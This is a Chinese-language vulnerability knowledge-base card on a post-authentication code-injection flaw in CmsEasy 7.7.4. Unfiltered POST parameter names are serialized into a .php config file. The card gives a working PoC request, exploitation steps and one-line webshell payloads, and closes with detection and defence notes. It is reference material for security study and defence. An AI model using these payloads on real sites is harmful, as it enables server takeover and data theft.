---
id: web-php-rce-cmseasy-table-tagconfig-serialize-param-name-injection
title: CmsEasy 7.7.4 后台自定义表配置 serialize(POST) 写入 category_<id>.php：只过滤值不过滤参数名，参数名注入 PHP 代码 Getshell
type: scenario
domain: web
path: web/php/rce
technique: cmseasy-tagconfig-serialize-post-key-php-injection
tags:
- php
- cmseasy
- cms
- file-write
- serialization
- code-injection
- webshell
- backend
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V870
  verified_at: '2026-11-16T18:27:59+08:00'
  notes: 已对照原文图10-12核对：edit_action 对 templatetag/shoptemplatetag 将 serialize(front::$post) 写入 config/tag/category_<id>.php、只过滤 tagcontent/tagform 值不过滤参数名；原文请求为 tiltleunm=1&<?%3Dphpinfo();?>=11，序列化键 s:15:"<?=phpinfo();?>"，访问 category_0.php 执行 phpinfo。已按原文修正 PoC 参数名/长度并澄清 <?= 不依赖 short_open_tag。未验证点：原文未给受影响版本区间。
url: /docs/web/php/rce/web-php-rce-cmseasy-table-tagconfig-serialize-param-name-injection/
draft: false
kb_aliases:
- CmsEasy 参数名写马
- serialize POST 参数名注入
- table_admin edit_action getshell
- category_0.php webshell
- CmsEasy 序列化代码注入
- tagfrom shopcontent
---

## 一句话结论

CmsEasy 7.7.4 后台自定义表（`templatetag`/`shoptemplatetag`）编辑保存时，代码把整个 `front::$post`（所有 POST 参数）`serialize()` 后 `file_put_contents` 到 `config/tag/category_<id>.php`；过滤只作用于 `tagcontent` 之类的**参数值**，没有过滤**参数名**，于是提交一个名为 `<?=phpinfo();?>`（或 `<?php phpinfo();?>`）的参数，其名字会作为序列化数组的键原样写进 `.php` 文件，访问 `/config/tag/category_0.php` 时 PHP 解析其中的 `<?...?>` 并执行，得到任意 PHP 代码执行/WebShell。

## 原理

- **入口**：`lib/admin/table_admin.php` 的 `edit_action()`，在 `$this->table == 'templatetag' || $this->table == 'shoptemplatetag'` 分支：
  `$path = ROOT . '/config/tag/category_' . intval(front::get('id')) . '.php';`
  `$tag_config = serialize(front::$post);`
  `file_put_contents($path, $tag_config);`
- **过滤面错位**：代码只对特定参数值做处理（如 `front::$post['tagcontent'] = stripslashes(stripslashes(front::$post['tagcontent']))`、对 `tagform`/`tagtemplate` 做正则校验），但 `serialize(front::$post)` 序列化的是**整个数组**，数组的键（参数名）来自 HTTP 请求、完全未经校验。
- **为什么参数名能执行**：序列化格式中键也是字符串，例如参数名 `<?=phpinfo();?>` 会写成 `s:15:"<?=phpinfo();?>";s:2:"11";`。目标文件扩展名是 `.php`，Web 服务器按 PHP 解析整个文件；PHP 词法扫描到 `<?=` 短回显标签即执行其中的 `phpinfo()`（`<?=` 自 PHP 5.4 起始终可用，不受 `short_open_tag` 影响），序列化的其余字节只是输出到页面的普通文本。若改用 `<?php ...?>` 完整标签作参数名，`php` 后需带空白（如 `<?php%20phpinfo();?>`）；写成 `<?phpinfo();?>` 这类无空白形式则依赖 `short_open_tag=On`。
- **文件名可预判**：路径里的 `id` 经 `intval()`，默认/可控为数字，得到 `config/tag/category_0.php` 这类固定文件名，无需目录爆破；`config/tag/` 在 web 根内、`.php` 可访问，直接请求即触发。
- **与文件上传/模板写入卡的区别**：本卡不依赖上传或路径穿越，缺陷在于「序列化整个请求数组」把不可信的参数名带进了 PHP 文件，属于对象/数组键注入。

## 触发条件

- 已取得 CmsEasy 后台管理员会话（自定义表编辑功能在后台）。
- 目标表类型为 `templatetag` 或 `shoptemplatetag`（请求 `tagfrom` 指定，如 `shopcontent`）。
- `config/tag/` 目录可写且位于 web 根内，PHP 可解析该目录文件。
- `<?=` 短回显标签自 PHP 5.4 起始终可用；若改用 `<?php ...?>` 完整标签作参数名，需在 `php` 后带空白。

## 利用步骤

1. 登录后台，进入自定义表/模板标签管理，选择 `templatetag` 或 `shoptemplatetag` 类型的表，打开编辑并抓包。
2. 发送 `POST /index.php?case=table&act=edit&admin_dir=admin&site=default&tagfrom=shopcontent`，body 保留正常字段，并追加参数名 payload：
   `submit=1&tagcontent=1&tiltleunm=1&<?=phpinfo();?>=11`
   （URL 编码后提交，参数名的值与普通参数相同，`tagcontent` 的值仍填正常内容以通过必要校验。）
3. 服务端 `serialize(front::$post)` 后写入 `config/tag/category_0.php`，响应 302 跳转、无回显。
4. 访问 `http://target/config/tag/category_0.php`，页面先输出序列化字符串，随后执行 `phpinfo()`。
5. 换参数名 `<?php%20@eval($_POST[1]);?>` 可写入一句话 WebShell，访问该 php 文件并 POST `1=...` 执行任意代码。

## PoC

请求（原文 Burp）：

```http
POST /index.php?case=table&act=edit&admin_dir=admin&site=default&tagfrom=shopcontent HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<管理员会话>; login_username=admin; login_password=<hash>

submit=1&tagcontent=1&tiltleunm=1&<?=phpinfo();?>=11
```

（参数名 `<?=phpinfo();?>` 在原始请求中按 URL 编码发送：`%3C%3F%3Dphpinfo()%3B%3F%3E=11`，原文 Burp 即 `<?%3Dphpinfo();?>=11`。）

写入结果（`config/tag/category_0.php` 内容开头类似）：

```
a:7:{s:10:"tagcontent";s:1:"1";s:8:"tiltleunm";s:1:"1";s:15:"<?=phpinfo();?>";s:2:"11";...}
```

访问 `http://target/config/tag/category_0.php` 执行 phpinfo。

## 变体与关联

- 参数名也可换成 `<?php system($_GET[c]);?>` 等任意代码；若 `id` 可控，可写 `category_<id>.php` 多个位置。
- 既有 CmsEasy 写文件卡（CVE-2021-42643 模板保存 sid 路径穿越、第三方代码 header/footer 写 html 被模板包含）均为不同入口/不同 sink；本卡是「序列化整包 POST → 参数名进 PHP 文件」的代码注入。
- 通用模式：任何 `serialize($_POST)`/`json_encode($_POST)` 后写入 `.php` 或可被 include 的文件，只过滤值不过滤键，都可能被参数名注入。

## 检测与防御

- 保存配置时只序列化白名单字段（显式构造数组），不要对 `$_POST` 整体序列化；对字段名做正则白名单。
- 配置目录移出 web 根或禁止 PHP 解析；写入前校验目标路径与扩展名。
- 检测：后台 `case=table&act=edit` 请求中出现含 `<?`/`?>`、括号、分号的异常参数名；`config/tag/*.php` 文件内容包含序列化数组与 PHP 标签；访问 `config/tag/` 下 php 的请求。
- 响应：删除恶意 `config/tag/category_*.php`，排查同入口其他写入；升级/修补该保存逻辑。

## 参考验证要点

- 原文图 10：`table_admin.php` `edit_action()` 中 `$path=ROOT.'/config/tag/category_'.intval(front::get('id')).'.php';`、`$tag_config=serialize(front::$post); file_put_contents($path,$tag_config);`，仅见对 `tagcontent`/`tagform` 值的过滤。
- 原文图 11：`POST case=table&act=edit&tagfrom=shopcontent`，body 含参数名 `<?=phpinfo();?>`。
- 原文图 12：访问 `config/tag/category_0.php` 先输出序列化数组、随后 phpinfo 执行（PHP 7.3.4）。
- 原文环境 CmsEasy 7.7.4 / PHP 7.3.4；原文未给出明确受影响版本区间，未填 affected_versions。
